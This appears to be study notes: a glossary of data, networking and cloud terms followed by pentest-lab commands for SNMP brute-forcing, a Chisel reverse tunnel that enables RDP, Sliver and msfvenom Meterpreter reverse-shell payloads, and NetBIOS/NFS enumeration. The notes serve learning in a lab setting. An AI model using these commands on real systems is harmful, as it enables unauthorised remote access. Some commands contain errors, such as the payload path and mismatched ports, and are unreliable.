# Terms
## Data
- Data Warehouse: a centralized data management **system designed to collect, integrate, store, and analyze large volumes of current and historical data from multiple sources**.
- Hadoop: Open source technology they allow **multiple servers that work in a cluster to analyze the data together**.
- Backup: A snapshot of the data you restore when something breaks

## Security:
- **Privilege Escalation act of moving from a lower-permission account to a higher-permission one** by abusing a flaw or a leftover misconfiguration.

## Networking
- Forward Proxy: Protects the client while making the request, it hides who is making the request.
- Reverse Proxy: A reverse proxy is a server that sits in front of your backend servers and receives requests from users on their behalf. It Protects the server it hides where the request is going.
- CDN: Network of Distributed servers, that delivers content to the user from the location closest to them.
- Cache: Stores frequently accessed data to reduce latency and application load.
- Load Balancer: Decides which server will handle your request.
- API Gateway: Checks if you are allowed to make a request and then route it to the right services.
- Monolith: Packages all the functionality user/notification in one application
- Microservices: Split these services into independent services, no single source of failure.
- DNS: Let's you find public services on the internet by name
- Service Discovery: Finds dynamic services talking to each other within a distributed system.
- Serverless: runs your services when triggers and stops after execution
- Bandwidth: Maximum capacity of data that can be transferred over a network.
- Throughput: Actual amount of data that's successfully transferred.
- Rate Limiting: Blocks the request above a defined threshold to protect your system.
- Throttling: Slows the request to manage them without blocking them completely.
- Synchronous Communication: Requires the sender and the receiver to be available at the same time.
- Asynchronous Communication: A sender fires a request and the receiver processes the request whenever its ready.
- Replication: Keeps a live copy of data to serve traffic instantly.
- API Gateway: A service that acts as a single entry point between clients and backend APIs, handling routing, authentication, rate limiting, etc.
- API endpoint: A specific URL/address where a client can access a particular API resource or operation.
- A DMZ (demilitarized zone): A subnetwork that acts as a secure buffer between a private internal network and untrusted external networks like the internet.
<img width="874" height="648" alt="634636396-ca8d53d4-467a-44a6-a170-b32353a43c80" src="https://github.com/user-attachments/assets/7f074668-c351-4585-951c-7502b9fa0b4d" />


## Virtualization
- Container: runs your application continuously on an infrastructure you manage.
- Vertical Scaling: Upgrading the resources, the process of increasing the capacity of an existing resource, such as a virtual machine (VM) or , by adding more power to it.
- Horizontal Scaling: the process of adding more machines or instances to your infrastructure to handle increased traffic or workloads.

## AWS
- A role is an identity with its own permissions, but no password or login of its own. Instead, its trust policy lists exactly who is allowed to "become" it, a user, another role, or an AWS service. That's the key difference from a user, a role always has to be handed to you by something that trusts you.
- Switch Role (the console version of sts:AssumeRole) temporarily swaps your active permissions for a role's, without logging out. Everything you do next happens as the role instead, until you switch back or the session expires.
- AWS Lambda runs a small piece of code on demand, without you managing a server. The console's Test form lets you run that code directly, feeding it whatever input you want and watching what it returns.



```
SNMP
Win7 Control Panel>On WMI SNMP provider under SNMP, run(services.msc)>add community strings public,private
Kali nmap -sV -p161-162 -sU <windows_IP>
nmap --script=snmp-brute.nse <Windows_IP> -p161 -sU 
snmpcheck -c private <windows_IP>
snmpset -v1 -c private <windows_IP> 1.3.6.1.2.1.1.5.0 s "r2" 
msfconsole>search snmp login> use 4> set RHOSTS <windows_IP>> set PASSWORD public> run
```

```
HTTP Tunneling
Install Chisel on Kali, Windows
kali:chisel server -p 9090 --reverse
windows:.\chisel.exe client <Kali_IP>:9090 R:3389:127.0.0.1:3389
Set-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Terminal Server" -Name "fDenyTSConnections" -Value 0
Kali:sudo apt install remmina
Add new connection profile on Remmina and connect.
```

```
Custom Payload
apt install sliver, sliver-server, mtls --lhost <kali_IP> --lport 7575, generate --mtls 192.168.231.159:7575 --os windows --arch amd64 --name virus --save /home/kali/Desktop, python3 -m http.server, download and run on windows, use <ID> to get shell
Using msfvenom -p windows/64x/meterpreter/reverse_tcp LHOST=<Kali_IP> LPORT=443 -f exe -o name.exe, download on windows, on kali use exploit/multi/handler, set payload windows/64x/meterpreter/reverse_tcp, set LHOST<KALIIP>, set LPORT 4444, run
```

```
NetBIOS Enumeration(Kali, Metasploitable2)
nmblookup -A <metasploitable_IP>
nbtscan <metasploitable_IP> <CIDR Value>
NFS Enumeration
nmap -sV -p111,2049 <target_IP>
ls -l /usr/share/nmap/scripts | grep nfs
```

